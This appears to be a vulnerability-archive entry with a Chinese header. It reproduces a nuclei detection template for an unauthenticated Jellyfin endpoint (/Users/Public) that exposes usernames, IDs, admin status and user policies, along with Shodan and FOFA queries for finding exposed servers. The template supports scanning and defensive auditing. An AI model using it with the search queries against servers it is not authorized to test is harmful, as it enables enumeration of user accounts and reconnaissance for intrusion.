---
title: 'jellyfin-public-users-exposure: Jellyfin Public Users - Exposure'
cve: ''
severity: 中危
type: ''
vendor: jellyfin
product: Jellyfin
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/jellyfin-public-users-exposure.yaml
biupoc_url: https://poc.biu.life/ti/3VcWeDzUE0KHZJuz_DdsIQepWvoT0XKcryD0A0OFoZK22braLpWo6umxXnwXvseOXmRV5HFlyY_JJfpm2_0UYfNa7NTzW38f
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/jellyfin-public-users-exposure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/jellyfin-public-users-exposure_28715
- https://cloud.projectdiscovery.io/?template=jellyfin-public-users-exposure
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
---

# jellyfin-public-users-exposure: Jellyfin Public Users - Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3VcWeDzUE0KHZJuz_DdsIQepWvoT0XKcryD0A0OFoZK22braLpWo6umxXnwXvseOXmRV5HFlyY_JJfpm2_0UYfNa7NTzW38f) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Jellyfin
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

The Jellyfin media server exposed user information via the public users API endpoint. This endpoint could have leaked sensitive data including usernames, user IDs, server IDs, administrator status, password configuration, login activity, and user policies without authentication.

## PoC

```yaml
id: jellyfin-public-users-exposure

info:
  name: Jellyfin Public Users - Exposure
  author: theamanrawat
  severity: medium
  description: |
    The Jellyfin media server exposed user information via the public users API endpoint. This endpoint could have leaked sensitive data including usernames, user IDs, server IDs, administrator status, password configuration, login activity, and user policies without authentication.
  reference:
    - https://github.com/jellyfin/jellyfin/issues/880
    - https://jellyfin.org/docs/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200,CWE-306
  metadata:
    max-request: 2
    verified: true
    shodan-query: http.title:"Jellyfin"
    fofa-query: title="Jellyfin"
  tags: misconfig,jellyfin,exposure,api,disclosure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/Users/Public"
      - "{{BaseURL}}/jellyfin/Users/Public"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"Name"'
          - '"ServerId"'
          - '"Id"'
          - '"Policy"'
          - '"Configuration"'
        condition: and

      - type: word
        part: content_type
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 490a00463044022057e463996fd16ef4a8aa3a607ea4f61fc5de590ba14a1162c5c39871df7a193202204b3633b23555165d6634120100537bff87739d5eb2d5360530cc01bfd819cc4e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_jellyfin-public-users-exposure-jellyfin-public-users-exposure.yaml`](../../pocs/2026/2026_jellyfin-public-users-exposure-jellyfin-public-users-exposure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/jellyfin-public-users-exposure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/jellyfin-public-users-exposure_28715
- https://cloud.projectdiscovery.io/?template=jellyfin-public-users-exposure
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
